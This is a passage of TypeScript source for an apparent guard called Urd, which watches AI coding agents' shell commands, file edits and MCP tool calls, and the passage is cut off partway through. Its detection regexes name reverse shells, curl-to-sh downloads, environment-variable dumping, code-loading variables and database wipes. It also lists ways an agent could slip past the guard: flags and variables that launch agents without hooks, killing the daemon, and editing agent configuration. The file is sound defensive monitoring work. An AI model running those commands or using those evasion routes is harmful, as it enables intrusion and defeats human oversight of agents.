import fs from "node:fs";
import { CLOUD_PROGRAMS, detectCloud } from "./cloud.js";
import path from "node:path";
import { analyzeShell, programName, scriptRun, type ShellAnalysis, type SimpleCommand } from "./shell.js";
import { matchesAny, resolveFrom } from "./paths.js";
import { mcpKind } from "./mcpTools.js";
import { redactSecrets } from "./redact.js";

/** Something a detector noticed about a tool call. The policy decides the tier. */
export interface Finding {
  detector: string;
  detail: string;
  /** The file involved, when there is one. */
  path?: string;
}

export interface DetectorContext {
  cwd: string;
  /**
   * Every folder a shell command might be running in after `cd` or `pushd`.
   * Relative paths are checked against all of them, so `cd ~/.claude && mv x settings.json`
   * is caught.
   */
  cwds?: string[];
  /** A `cd` went somewhere we can't know (a variable, `cd -`). */
  cwdUnknown?: boolean;
  home: string;
  protectedPaths: string[];
  secretPaths: string[];
  protectedBranches: string[];
  /** The Fly.io app that runs Urd's relay, if a phone is paired through one. */
  urdRelayApp?: string | null;
  /** The project's package.json scripts, so `npm run x` can be checked by what x runs. */
  scripts?: Record<string, string>;
  /** For a write to package.json: the scripts the file has now (null: couldn't be read). */
  existingScripts?: Record<string, string> | null;
  /** How deep we are inside scripts that run scripts. */
  scriptDepth?: number;
  /** The text of script files the command runs, read by the hook before it runs. */
  files?: Record<string, string>;
  /** Secrets files inside the folder the command works in (absolute paths), for recursive searches. */
  nearbySecrets?: string[];
}

/** Programs that only read the files they are given. */
const READ_ONLY = new Set([
  "cat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "ag", "ls", "stat", "file",
  "wc", "diff", "cmp", "md5", "md5sum", "shasum", "sha1sum", "sha256sum", "jq", "yq", "bat", "view",
  "test", "[", "realpath", "readlink", "dirname", "basename", "echo", "printf", "type", "which",
  "cut", "nl", "tac", "rev", "od", "hexdump", "strings", "column", "fold", "expand", "unexpand", "paste", "comm", "join",
]);

/** Read-only unless given an option that writes. */
function isReadOnly(prog: string, args: string[]): boolean {
  if (READ_ONLY.has(prog)) return true;
  if (prog === "sed") {
    // sed -i edits in place; a `w file` command in the script writes too.
    return !args.some((a) => /^-[a-zA-Z]*i/.test(a) || a.startsWith("--in-place")) && !args.some((a) => /(^|[;\s}])[wW]\s+\S/.test(a));
  }
  if (prog === "sort") return !args.some((a) => a === "-o" || a.startsWith("--output") || /^-[a-zA-Z]*o/.test(a));
  if (prog === "uniq") return args.filter((a) => !a.startsWith("-")).length <= 1;
  return false;
}

/** Programs whose arguments are mostly files. An argument Urd can't work out there means it can't tell which file. */
const FILE_PROGRAMS = new Set([
  "cat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "ag", "sed", "awk", "gawk", "cut", "sort", "uniq",
  "diff", "cmp", "nl", "tac", "rev", "od", "xxd", "hexdump", "strings", "base64", "bat", "view", "jq", "yq",
  "cp", "mv", "rm", "ln", "tee", "touch", "truncate", "chmod", "chown", "chgrp", "install", "shred", "srm", "dd", "find",
  "source", ".", "python", "python3", "node", "ruby", "perl", "php", "bash", "sh", "zsh", "dash", "ksh",
  "open", "vim", "vi", "nano", "emacs", "code", "tar", "zip", "unzip", "gzip", "gunzip", "scp", "rsync", "sftp",
]);

/** Programs that show a file's name, size or type, never its contents. */
const LOOKS_FROM_OUTSIDE = new Set(["ls", "wc", "stat", "du", "test", "["]);

/** Programs that never touch the files named in their arguments. */
const NO_FILE_ARGS = new Set(["echo", "printf", "true", "false", ":", "exit", "return", "sleep", "shift", "set", "unset", "wait", "cd", "pushd", "popd", "chdir"]);

/** Files that tell agents what to run and which tools to use. Changing them can switch Urd's MCP proxy off. */
const AGENT_CONFIG_PATHS = [
  "~/.claude.json", "~/.claude/CLAUDE.md", "~/.claude/commands/**", "~/.claude/agents/**", "~/.claude/skills/**",
  "~/.claude/hooks/**", "~/.claude/plugins/**", "**/.mcp.json", "~/.cursor/mcp.json", "**/.cursor/mcp.json", "**/.cursor/hooks.json", "**/.agents/hooks.json", "~/.gemini/config/**",
  "~/Library/Application Support/Claude/claude_desktop_config.json", "~/.config/Claude/claude_desktop_config.json", "~/.codex/**",
];

/** Files that run automatically: shell startup files, login items, scheduled jobs, git hooks. */
const STARTUP_PATHS = [
  "~/.zshrc", "~/.zshenv", "~/.zprofile", "~/.zlogin", "~/.zlogout", "~/.bashrc", "~/.bash_profile", "~/.bash_login",
  "~/.bash_logout", "~/.profile", "~/.config/fish/**", "~/.config/autostart/**", "~/Library/LaunchAgents/**",
  "/Library/LaunchAgents/**", "/Library/LaunchDaemons/**", "/etc/cron*/**", "/etc/profile", "/etc/zshrc", "/etc/bashrc",
  "**/.git/hooks/**", "**/.githooks/**", "**/.husky/**", "**/.envrc", "**/lefthook.yml", "**/.lefthook.yml",
];

/** Urd's own files. Reading them is how an agent would learn exactly what Urd checks. */
const URD_PATHS = [
  "/usr/local/etc/urd/**", "/usr/local/lib/urd/**", "/usr/local/var/urd/**", "/usr/local/var/log/urd/**",
  "/Library/Urd/**", "/etc/urd/**", "/var/lib/urd/**", "/opt/urd/**", "~/.urd/**",
];
/** Folders that hold Urd, its hooks or an agent's settings: moving one of these takes what's inside with it. */
const URD_PARENTS = [...URD_PATHS.map((p) => p.replace(/\/\*\*$/, "")), "/Library/Application Support/ClaudeCode", "/etc/claude-code", "/Library/Application Support/Cursor", "/etc/cursor", "~/.claude/settings.json", "~/.cursor/hooks.json", "~/.gemini/config/hooks.json"];

/** Workflows that run by themselves on the code host, with the project's own keys. */
const CI_PATHS = ["**/.github/workflows/**", "**/.gitlab-ci.yml", "**/.circleci/config.yml", "**/azure-pipelines.yml", "**/bitbucket-pipelines.yml", "**/Jenkinsfile"];

/** Your own folders at the top of your home: moving one away is a loss, wherever it goes. */
const PERSONAL = /^(Documents|Desktop|Downloads|Pictures|Movies|Music|Library|Videos|Applications|code|projects|src|work|dev)$/i;

/** Variables that make programs load code of someone's choosing before they start. */
const LOADS_CODE = /^(LD_PRELOAD|LD_AUDIT|LD_LIBRARY_PATH|DYLD_INSERT_LIBRARIES|DYLD_LIBRARY_PATH|BASH_ENV|PYTHONSTARTUP|PERL5OPT|RUBYOPT|NODE_REPL_EXTERNAL_MODULE)$/;
const NODE_LOADS = /(^|\s)(-r|--require|--import|--loader|--experimental-loader|--env-file)(=|\s|$)/;

const SQL_WIPE = /\b(drop\s+(table|database|schema|index|collection)|truncate\s+(table\s+)?\w+|delete\s+from\s+[\w."`]+\s*(;|"|'|$))/i;

/** Scripts npm and its cousins run by themselves on install or publish. */
const LIFECYCLE_SCRIPTS = ["preinstall", "install", "postinstall", "prepare", "prepublish", "prepublishOnly", "prepack", "postpack"];

/** What an agent writes into a file: the new text, however the tool carries it. */
function writtenText(input: Record<string, unknown>): string {
  const parts: string[] = [];
  for (const k of ["content", "new_string", "new_source"]) if (typeof input[k] === "string") parts.push(input[k] as string);
  if (Array.isArray(input.edits)) for (const e of input.edits as Array<Record<string, unknown>>) if (typeof e?.new_string === "string") parts.push(e.new_string);
  return parts.join("\n").slice(0, 512 * 1024);
}
/** What it replaces, for edits: so text that was already there isn't flagged. */
function replacedText(input: Record<string, unknown>): string {
  const parts: string[] = [];
  if (typeof input.old_string === "string") parts.push(input.old_string);
  if (Array.isArray(input.edits)) for (const e of input.edits as Array<Record<string, unknown>>) if (typeof e?.old_string === "string") parts.push(e.old_string);
  return parts.join("\n");
}

const PRIVATE_IP = /^(127\.|10\.|0\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.)/;

/**
 * Code an agent writes that does something its task rarely needs: run text it has just
 * decoded, collect every environment variable, open a shell to another machine, or fetch
 * and run a script. Checked in what's added, not what was already there.
 */
export function suspiciousCode(added: string, before = ""): string | null {
  const has = (re: RegExp) => re.test(added) && !re.test(before);
  // Decoding text and running it: the usual way to hide what code does. Either order, nearby,
  // however the run call is named (const run = execSync; run(...)).
  const DECODE = /atob\(|b64decode|base64\.decode|fromCharCode|Buffer\.from\([^)]{0,200}['"](base64|hex)['"]|codecs\.decode|bytes\.fromhex/g;
  const RUN = /\b(eval|exec|execSync|execFile|spawn|spawnSync|Function|system|popen|subprocess|os\.system|child_process|vm\.run\w*)\b/;
  for (const m of added.matchAll(DECODE)) {
    const near = added.slice(Math.max(0, m.index! - 300), m.index! + 300);
    if (RUN.test(near) && !before.includes(near.trim())) return "decodes hidden text and runs it";
  }
  if (has(/\/dev\/tcp\/|\bnc\s+(-\w+\s+)*-e\b|bash\s+-i\s*>&|socket\.socket\([^)]*\)[\s\S]{0,300}\.connect\([\s\S]{0,200}(subprocess|pty\.spawn|os\.dup2)/)) return "opens a shell to another machine";
  if (has(/(curl|wget)[^\n|]{0,300}\|\s*(sudo\s+)?(ba|z|da)?sh\b/)) return "downloads a script and runs it";
  if (has(/JSON\.stringify\(\s*process\.env\s*\)|dict\(\s*os\.environ\s*\)|os\.environ\.copy\(\)|Object\.(entries|keys|values)\(\s*process\.env\s*\)/)) return "collects every environment variable, which includes your keys";
  for (const m of added.matchAll(/https?:\/\/(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?/g)) {
    if (!PRIVATE_IP.test(m[1]!) && !before.includes(m[0])) return `sends to a bare IP address (${m[1]}) rather than a named site`;
  }
  return null;
}

const FILE_WRITE_TOOLS = new Set(["Write", "Edit", "MultiEdit", "NotebookEdit"]);
const FILE_READ_TOOLS = new Set(["Read", "Grep", "Glob", "LS"]);

// ---------------------------------------------------------------------------
// Entry points
// ---------------------------------------------------------------------------

// ---- Urd's own relay. The daemon puts its Fly.io app name in the policy (urdRelayApp), so
// changing that app from an agent is tampering with Urd: a changed relay could serve a changed
// phone app.

/** The Fly.io app behind a relay address, or null. */
export function relayAppOf(url: string | null | undefined): string | null {
  if (!url) return null;
  try {
    const host = new URL(url).hostname.toLowerCase();
    return host.endsWith(".fly.dev") ? host.slice(0, -".fly.dev".length) : null;
  } catch {
    return null;
  }
}

const CLOUD_API = /\b(api\.machines\.dev|api\.fly\.io|api\.vercel\.com|api\.netlify\.com|api\.heroku\.com|api\.cloudflare\.com|api\.digitalocean\.com|management\.azure\.com|api\.render\.com|backboard\.railway\.app)\b/i;

function cmdCwd(ctx: DetectorContext): string {
  return ctx.cwd;
}

/** The Fly.io app a fly command acts on: -a/--app, else the fly.toml in the folder it runs in. */
function flyApp(args: string[], cwd: string): string | null {
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "-a" || a === "--app") return (args[i + 1] ?? "").toLowerCase();
    if (a.startsWith("--app=")) return a.slice(6).toLowerCase();
  }
  let config = "fly.toml";
  for (let i = 0; i < args.length; i++) {
    if (args[i] === "-c" || args[i] === "--config") config = args[i + 1] ?? config;
    else if (args[i]!.startsWith("--config=")) config = args[i]!.slice(9);
  }
  try {
    const text = fs.readFileSync(path.resolve(cwd, config), "utf8").slice(0, 20_000);
    const m = /^\s*app\s*=\s*["']([^"']+)["']/m.exec(text);
    return m ? m[1]!.toLowerCase() : null;
  } catch {
    return null;
  }
}

/** fly commands that only look. */
function flyReadOnly(args: string[]): boolean {
  const w: string[] = [];
  for (let i = 0; i < args.length; i++) {
    if (/^(-a|--app|-c|--config|-r|--region)$/.test(args[i]!)) { i++; continue; }
    if (!args[i]!.startsWith("-")) w.push(args[i]!);
  }
  const [a = "", b = ""] = w;
  return /^(status|logs|version|help|doctor|platform|docs)$/.test(a) || (a === "apps" && b === "list") || (a === "secrets" && b === "list") || (a === "machine" && /^(list|status)$/.test(b)) || (a === "auth" && b === "whoami");
}

const CONSOLES = new Set(["bash", "sh", "zsh", "dash", "ksh", "fish", "python", "python3", "node", "ruby", "irb", "perl", "php", "lua", "bun", "deno", "psql", "mysql", "sqlite3", "redis-cli", "mongosh", "ssh", "nc", "ncat", "screen", "tmux", "script", "expect", "ftp", "sftp", "telnet", "gdb", "vim", "vi", "nano", "emacs"]);
/** Starts something that then waits for typing: a shell, an interpreter or a console with no work of its own. */
export function opensShell(command: string): boolean {
  return analyzeShell(command).commands.some((c) => {
    const prog = path.basename(c.argv[0] ?? "").replace(/^(python|ruby|perl|php|lua)[\d.]+$/, "$1");
    // A bare shell is marked as fed by a pipe even when there's none (it's asked about either way).
    if (!CONSOLES.has(prog) || (c.pipedInput && command.includes("|")) || c.stdinText !== undefined) return false;
    const rest = c.argv.slice(1);
    if (rest.some((a) => /^-([a-z]*i|-interactive)$/.test(a)) && !/^(perl|ruby)$/.test(prog)) return true;
    const plain = rest.filter((a) => !a.startsWith("-"));
    if (/^(ssh|sftp|telnet|psql|mysql|sqlite3|redis-cli|mongosh)$/.test(prog)) return !rest.some((a) => /^(-c|-e|-f|--command|--eval|--file|--execute)/.test(a)) && plain.length <= 1;
    if (/^(vim|vi|nano|emacs|screen|tmux|script|expect|gdb|ftp|nc|ncat)$/.test(prog)) return true;
    return plain.length === 0 && !rest.some((a) => /^(-[a-z]*[cepmr]|--(version|help|eval|print|command|test|check)|-v|-V|-h)/.test(a));
  });
}

/** Ways to start an agent with Urd's hooks left out. */
const SKIPS_HOOKS = /\b(OPENCODE_PURE|OPENCODE_TEST_MANAGED_CONFIG_DIR|GEMINI_CLI_SYSTEM_SETTINGS_PATH|GEMINI_CLI_SYSTEM_DEFAULTS_PATH)=|\bopencode\b[^;&|]*\s--pure\b|\bcodex\b[^;&|]*features\.hooks\s*=|\bcodex\b[^;&|]*--disable[= ]hooks\b/;

export function detectShell(command: string, ctx: DetectorContext): Finding[] {
  const analysis = analyzeShell(command);
  const findings: Finding[] = [];
  const add = (detector: string, detail: string, file?: string) => findings.push({ detector, detail, path: file });

  // Hosting APIs, called directly: with a login token they can change running apps, Urd's relay included.
  const api = CLOUD_API.exec(command);
  if (api) {
    if (ctx.urdRelayApp && new RegExp(`\\b${ctx.urdRelayApp.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}\\b`).test(command)) add("tamper-urd", `Calls ${api[0]} about Urd's own relay (${ctx.urdRelayApp}). That could change the phone app you approve with.`);
    else add("cloud-access-change", `Calls ${api[0]} directly, which can change running apps and who can reach them`);
  }

  if (SKIPS_HOOKS.test(command)) add("tamper-urd", "Starts an agent without Urd's checks");
  if (analysis.tooDeep) add("unanalyzable", "Commands are nested too deeply to check");
  if (analysis.malformed) add("unanalyzable", "The command has unclosed quotes or brackets");

  // Root can switch Urd off, so getting it always needs a person.
  // Found by the parser, so /usr/bin/sudo, 'sudo', su\do and bash -c 'sudo …' count too.
  if (analysis.elevated.length || /(^|[\s;&|(`/])(sudo|doas|pkexec|run0)\s/.test(command)) {
    add("admin-rights", "Runs with administrator (root) rights, which could switch Urd off");
  }
  if (/with\s+administrator\s+privileges/i.test(command)) add("admin-rights", "Asks macOS for an administrator password to run a command as root");
  // A password handed to sudo means the agent has it: sudo -S reads it from input, -A from a helper program.
  if (/\bsudo['"]?\s+(?:\S+\s+)*?(-[A-Za-z]*[SA][A-Za-z]*\b|--stdin\b|--askpass\b)/.test(command) || /SUDO_ASKPASS=/.test(command)) {
    add("sudo-password", "Gives sudo a password from a program instead of you typing it");
  }

  if (SQL_WIPE.test(command)) add("sql-destructive", "Deletes database tables or all rows");
  for (const c of analysis.commands) {
    const wipe = databaseWipe(c.argv);
    if (wipe) {
      add("database-wipe", wipe);
      break;
    }
  }

  const shellCtx = withDirectoryChanges(analysis, ctx);
  for (const code of analysis.inlineCode) detectInlineCode(code, shellCtx, add);

  // Follow variables through the command line: f=.env; cat $f
  const vars = new Map<string, { values: string[]; unknown: boolean }>();
  for (const cmd of analysis.commands) {
    if (cmd.assigns) {
      for (const a of cmd.assigns) {
        if (LOADS_CODE.test(a.name) || (a.name === "NODE_OPTIONS" && a.values.some((v) => NODE_LOADS.test(v)))) add("env-code-load", `Sets ${a.name}, which makes programs load other code before they start`);
        const vals: string[] = [];
        let unknown = a.unknown;
        for (const v of a.values) {
          const e = expandWord(v, vars, shellCtx);
          vals.push(...e.values);
          unknown = unknown || e.unresolved;
        }
        vars.set(a.name, { values: Array.from(new Set(vals)).slice(0, 32), unknown });
      }
      if (cmd.argv.length === 0) continue;
    }
    detectCommand(cmd, shellCtx, add, vars);
  }
  detectScriptFiles(analysis, shellCtx, add);
  detectHelperFiles(analysis, shellCtx, add);
  // kill -9 $(pgrep -f "urd daemon"): the process to stop is named inside a substitution.
  if (analysis.commands.some((c) => ["kill", "pkill", "killall"].includes(programName(c))) && /\burd\b/i.test(command)) {
    add("tamper-urd", "Tries to stop Urd's process");
  }
  return dedupe(findings);
}

/**
 * Scripts a command runs: `bash x.sh`, `./x.sh`, `source x.sh`, `python x.py`. Their text comes
 * from the same command line (echo '…' > x.sh && bash x.sh) or from the hook, which reads the
 * file before the command runs. What the script does is checked like the command itself.
 */
function detectScriptFiles(analysis: ShellAnalysis, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  if ((ctx.scriptDepth ?? 0) >= 4) return;
  const resolve = (p: string) => path.resolve(ctx.cwd, p.replace(/^~(?=\/|$)/, ctx.home));
  const written = new Map<string, string | null>(); // file → its text, or null when it can't be known
  for (const cmd of analysis.commands) {
    const prog = programName(cmd);
    const targets = [...cmd.redirectsOut];
    if (prog === "tee") targets.push(...cmd.argv.slice(1).filter((a) => !a.startsWith("-")));
    if (targets.length) {
      let text: string | null = null;
      if (prog === "echo" && !cmd.dynamicArgs?.some(Boolean)) text = cmd.argv.slice(1).filter((a) => !/^-[neE]+$/.test(a)).join(" ");
      else if (prog === "printf" && !cmd.dynamicArgs?.some(Boolean)) text = cmd.argv.slice(1).join(" ").replace(/\\n/g, "\n").replace(/\\t/g, "\t");
      else if ((prog === "cat" || prog === "tee") && cmd.stdinText !== undefined && !cmd.pipedInput) text = cmd.stdinText;
      for (const t of targets) written.set(resolve(t), text);
    }
    // curl -o x.sh … && bash x.sh: what was downloaded can't be seen.
    if (prog === "curl" || prog === "wget") {
      cmd.argv.forEach((a, i) => {
        const next = cmd.argv[i + 1];
        const url = /^(https?|ftp):\/\//.test(a) ? a.replace(/[?#].*$/, "").split("/").pop() : undefined;
        if (((prog === "curl" && (/^-[A-Za-z]*o$/.test(a) || a === "--output")) || (prog === "wget" && (/^-[A-Za-z]*O$/.test(a) || a === "--output-document"))) && next) written.set(resolve(next), null);
        else if (url && (prog === "wget" || cmd.argv.some((x) => /^-[A-Za-z]*O[A-Za-z]*$/.test(x) || x.startsWith("--remote-name")))) written.set(resolve(url), null);
      });
    }
    const run = scriptRun(cmd);
    if (!run) continue;
    const abs = resolve(run.path);
    const name = path.basename(run.path);
    const fromLine = written.has(abs);
    const text = fromLine ? written.get(abs)! : (ctx.files?.[run.path] ?? ctx.files?.[abs]
      // After a cd, the script is somewhere else: look in every folder this could be running in.
      ?? (ctx.cwds ?? []).map((d) => ctx.files?.[path.resolve(d, run.path)]).find((t) => t !== undefined) ?? null);
    if (text === null) {
      // Created a moment ago by something whose output can't be seen (curl … > x.sh && bash x.sh).
      if (fromLine) add("unanalyzable", `Runs ${name}, which this same command creates, so Urd can't see what it does`);
      continue;
    }
    let kind = run.kind;
    if (kind === "auto") {
      const bang = /^#!\s*(\S+)(?:\s+(\S+))?/.exec(text);
      const interp = bang ? path.basename(bang[1] === "/usr/bin/env" ? bang[2] ?? "" : bang[1]!) : "sh";
      kind = /^(sh|bash|zsh|dash|ksh)$/.test(interp) ? "shell" : "code";
    }
    if (kind === "shell") {
      for (const f of detectShell(text.slice(0, 100_000), { ...ctx, files: ctx.files, scriptDepth: (ctx.scriptDepth ?? 0) + 1 })) {
        add(f.detector, `The script ${name}: ${f.detail.charAt(0).toLowerCase()}${f.detail.slice(1)}`, f.path);
      }
    } else {
      detectInlineCode(text.slice(0, 100_000), ctx, (d, detail, file) => add(d, `The script ${name}: ${detail.charAt(0).toLowerCase()}${detail.slice(1)}`, file));
    }
  }
}

const VAR_REF = /\$\{([A-Za-z_][A-Za-z0-9_]*)[^}]*\}|\$([A-Za-z_][A-Za-z0-9_]*)|\$\{?[0-9@*#?!$-]\}?|\$\(…\)/g;

/** Every value a word may take, given the variables set earlier on the command line. */
function expandWord(word: string, vars: Map<string, { values: string[]; unknown: boolean }>, ctx: DetectorContext): { values: string[]; unresolved: boolean } {
  if (!word.includes("$")) return { values: [word.replace(/^~(?=\/|$)/, ctx.home)], unresolved: false };
  let unresolved = false;
  let results = [""];
  let last = 0;
  for (const m of word.matchAll(VAR_REF)) {
    const literal = word.slice(last, m.index);
    last = m.index! + m[0].length;
    const name = m[1] ?? m[2];
    let options: string[];
    if (!name) {
      unresolved = true;
      options = [""];
    } else if (vars.has(name)) {
      const v = vars.get(name)!;
      if (v.unknown) unresolved = true;
      options = v.values.length ? v.values : [""];
    } else if (name === "HOME") options = [ctx.home];
    else if (name === "PWD") options = [path.resolve(ctx.cwd)];
    else if (name === "TMPDIR") options = ["/tmp"];
    else if (name === "USER" || name === "LOGNAME") options = [path.basename(ctx.home)];
    else {
      unresolved = true;
      options = [""];
    }
    const next: string[] = [];
    for (const r of results) for (const o of options) if (next.length < 64) next.push(r + literal + o);
    results = next;
  }
  const tail = word.slice(last);
  return { values: Array.from(new Set(results.map((r) => (r + tail).replace(/^~(?=\/|$)/, ctx.home)))), unresolved };
}

/** Turn a shell wildcard into a regular expression. `*` doesn't match a leading dot, as in bash and zsh. */
function shellGlobToRegExp(pattern: string): RegExp {
  let re = "";
  let segStart = true;
  for (let i = 0; i < pattern.length; i++) {
    const c = pattern[i]!;
    if (c === "*") {
      re += segStart ? "(?!\\.)[^/]*" : "[^/]*";
    } else if (c === "?") {
      re += segStart ? "(?!\\.)[^/]" : "[^/]";
    } else if (c === "[") {
      const named = /^\[[!^]?(?:\]?[^\]]*?\[:\w+:\])+[^\]]*\]/.exec(pattern.slice(i));
      const j = named ? i + named[0].length - 1 : pattern.indexOf("]", i + (/[!^]/.test(pattern[i + 1] ?? "") ? 3 : 2));
      if (j < 0) re += "\\[";
      else {
        const set = pattern.slice(i + 1, j).replace(/^[!^]/, "");
        const not = set.length < j - i - 1;
        // What JavaScript can't read (a named set, a backwards range) counts as "any character":
        // it can only match more than the shell would.
        let one = "[" + (not ? "^/" : "") + set.replace(/[\\\][^]/g, "\\$&") + "]";
        try {
          if (/\[:/.test(set)) one = "[^/]";
          else new RegExp(one);
        } catch {
          one = "[^/]";
        }
        re += one;
        i = j;
      }
    } else re += c.replace(/[.+^${}()|\\]/g, "\\$&");
    segStart = c === "/";
  }
  return new RegExp("^" + re + "$");
}

/** Example file names a policy pattern stands for, e.g. "**\/.env.*" -> ".env.x". */
function samplesFor(glob: string, dirs: string[], home: string): string[] {
  const g = glob.replace(/^~(?=\/|$)/, home);
  const lastSeg = g.split("/").pop() ?? g;
  const name = lastSeg === "**" ? "x" : lastSeg.replace(/\*\*/g, "x").replace(/\*/g, "x").replace(/\?/g, "x");
  const out = dirs.map((d) => path.join(d, name));
  if (g.startsWith("/")) out.push(g.replace(/\/\*\*(?=\/|$)/g, "").replace(/\*/g, "x").replace(/\?/g, "x") + (lastSeg === "**" ? "/x" : ""));
  return out;
}

/** Could this wildcard match one of these protected or secret files? */
function globHit(token: string, globs: string[], ctx: DetectorContext): string | null {
  const dirs = ctx.cwds ?? [ctx.cwd];
  for (const d of dirs) {
    const abs = resolveFrom(token, d, ctx.home);
    const re = shellGlobToRegExp(abs);
    const dir = path.dirname(abs);
    const tokenDirs = /[*?[]/.test(dir) ? [] : [dir];
    for (const g of globs) {
      for (const sample of samplesFor(g, tokenDirs, ctx.home)) {
        if (re.test(sample) && matchesAny(sample, [g], ctx.home)) return sample;
      }
    }
  }
  return null;
}

/** Look inside python -c, node -e, heredoc scripts and the like. */
function detectInlineCode(code: string, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  if (/rmtree|os\.remove|os\.unlink|unlinkSync|rmSync|\bfs\.rm\b|rm\s+-[a-z]*r|subprocess|os\.system|os\.popen|child_process|execSync|spawnSync|\bexec\(|system\(|`[^`]*`/i.test(code)) {
    add("inline-code-risky", "Inline script deletes files or runs other commands");
  }
  if (/b64decode|base64|fromCharCode|\bchr\(|codecs\.|rot13|__import__|getattr\(|\beval\(|compile\(|unhexlify|bytes\.fromhex/i.test(code)) {
    add("inline-code-risky", "Inline script hides what it does (decoding, eval or dynamic imports)");
  }
  // Talking to Urd's socket directly skips the command line Urd checks (curl --unix-socket is caught elsewhere).
  if (/urd\.sock\b|\/run\/urd\b|\/var\/run\/urd\b|URD_SOCKET|URD_PORT|(127\.0\.0\.1|localhost):7341\b/.test(code)) {
    add("tamper-urd", "Inline script talks to Urd's daemon directly");
  }
  const deletes = /rmtree|rmSync|\brm\(|removedirs|rimraf|\bfs\.rm\b|FileUtils\.rm_r|rm\s+-[a-z]*r/i.test(code);
  const homeOrRoot = /expanduser\(\s*['"]~\/?['"]\s*\)|Path\.home\(\)|\bhomedir\(\)|environ(\.get)?\(?\[?\s*['"]HOME['"]|process\.env\.HOME|ENV\[['"]HOME['"]\]|Dir\.home|['"](~|\/|~\/|\/Users\/?|\/home\/?)['"]/.test(code);
  if (deletes && homeOrRoot) add("rm-root-or-home", "Inline script deletes your home folder or the whole disk");

  const writes = /open\([^)]*,\s*['"][^'"]*[wax+]|\.write(_text|_bytes)?\(|writeFile|appendFile|createWriteStream|rename|replace\(|copyfile|shutil\.(copy|move)|unlink|remove\(|chmod|symlink|File\.write|IO\.write/.test(code);
  // Strings in the code, with simple concatenations joined: '.e' + 'nv' -> '.env'
  const joined = code.replace(/(['"])\s*\+\s*\1/g, "");
  const literals = new Set<string>();
  for (const src of [code, joined]) {
    for (const m of src.matchAll(/(['"])((?:\\.|(?!\1)[^\\\n])*)\1/g)) {
      const v = m[2]!;
      if (v.length > 0 && v.length < 300 && !/\s{2,}/.test(v)) literals.add(v);
    }
  }
  for (const lit of literals) {
    const sec = hit(lit, ctx.secretPaths, ctx) ?? (/[*?[]/.test(lit) ? globHit(lit, ctx.secretPaths, ctx) : null);
    if (sec) add("secret-access", `Inline script uses a secrets file: ${sec}`, sec);
    if (writes) {
      const prot = hit(lit, ctx.protectedPaths, ctx);
      if (prot) add("protected-path-write", `Inline script changes a protected file: ${prot}`);
      const start = hit(lit, STARTUP_PATHS, ctx);
      if (start) add("startup-file-write", `Inline script changes a file that runs automatically: ${start}`);
      const conf = hit(lit, AGENT_CONFIG_PATHS, ctx);
      if (conf && !prot) add("agent-config-write", `Inline script changes an agent's configuration: ${conf}`);
    }
  }
}

const CD_PROGRAMS = new Set(["cd", "pushd", "chdir"]);

/**
 * Work out every folder the command may run in. Order inside subshells and
 * substitutions is hard to follow exactly, so we keep all candidates: a path
 * is flagged if it is risky from any of them.
 */
function withDirectoryChanges(analysis: ShellAnalysis, ctx: DetectorContext): DetectorContext {
  let cwds = [path.resolve(ctx.cwd)];
  let unknown = false;
  for (const cmd of analysis.commands) {
    if (!CD_PROGRAMS.has(programName(cmd))) continue;
    const target = cmd.argv.slice(1).find((a) => !a.startsWith("-") || a === "-");
    if (target === undefined) {
      cwds.push(path.resolve(ctx.home));
      continue;
    }
    if (target === "-" || /\$\(|`/.test(target) || (/\$/.test(target) && !/^\$\{?HOME\}?(\/|$)/.test(target))) {
      unknown = true;
      continue;
    }
    const next = cwds.map((c) => resolveFrom(target, c, ctx.home));
    cwds = Array.from(new Set([...cwds, ...next])).slice(0, 32);
  }
  return { ...ctx, cwds, cwdUnknown: unknown };
}

/** Absolute paths a token may refer to, given every possible working folder. */
function candidates(token: string, ctx: DetectorContext): string[] {
  const dirs = ctx.cwds ?? [ctx.cwd];
  return Array.from(new Set(dirs.map((d) => resolveFrom(token, d, ctx.home))));
}

/**
 * Does the token hit one of these globs? When a `cd` went somewhere unknown,
 * a relative path is also compared by its ending, e.g. `settings.json`
 * against `~/.claude/settings.json`.
 */
function hit(token: string, globs: string[], ctx: DetectorContext): string | null {
  for (const abs of candidates(token, ctx)) {
    if (matchesAny(abs, globs, ctx.home)) return abs;
  }
  const relative = !token.startsWith("/") && !token.startsWith("~") && !token.startsWith("$");
  if (ctx.cwdUnknown && relative && token !== "." && token !== "..") {
    const tail = "/" + token.replace(/^\.\//, "");
    for (const g of globs) {
      const expanded = g.replace(/^~/, ctx.home);
      if (expanded.endsWith(tail) || (!g.includes("/") && matchesAny("/x" + tail, [g], ctx.home))) return tail.slice(1);
    }
  }
  return null;
}

const MCP_WRITES = /(write|edit|create|move|rename|delete|remove|put|upload|patch|update|append|save|mkdir|copy)/i;
const MCP_SHELL = /(^|[_-])(run|exec|execute|shell|bash|command|terminal|cmd|sh)([_-]|$)/i;

/**
 * MCP tools: look at what's inside the arguments. A path to a secrets file is a
 * secrets read, whatever the tool is called; a command for a shell-like tool is
 * checked like a shell command.
 */
export function detectMcpTool(toolName: string, input: Record<string, unknown>, ctx: DetectorContext): Finding[] {
  const findings: Finding[] = [];
  const add = (detector: string, detail: string, file?: string) => findings.push({ detector, detail, path: file });
  const tool = toolName.replace(/^mcp__/, "");
  const writes = MCP_WRITES.test(tool);
  const strings: Array<[string, string]> = [];
  const walk = (v: unknown, key: string, depth: number) => {
    if (strings.length > 200 || depth > 4) return;
    if (typeof v === "string") strings.push([key, v]);
    else if (Array.isArray(v)) v.forEach((x) => walk(x, key, depth + 1));
    else if (v && typeof v === "object") for (const [k, x] of Object.entries(v)) walk(x, k, depth + 1);
  };
  walk(input, "", 0);
  const kind = mcpKind(toolName);
  const what = tool.split("__").pop()!;
  const via = toolName.replace(/^mcp__/, "").split("__")[0]!;
  if (kind === "delete") add("mcp-delete", `${via} would delete something with ${what}`);
  else if (kind === "money") add("money-move", `${via} would move money with ${what}`);
  else if (kind === "send") add("mcp-send", `${via} would send or publish something with ${what}`);
  for (const [key, v] of strings) {
    const isCommand = /^(command|cmd|script|shell)$/i.test(key) || (MCP_SHELL.test(tool) && /^(command|cmd|input|args?)$/i.test(key));
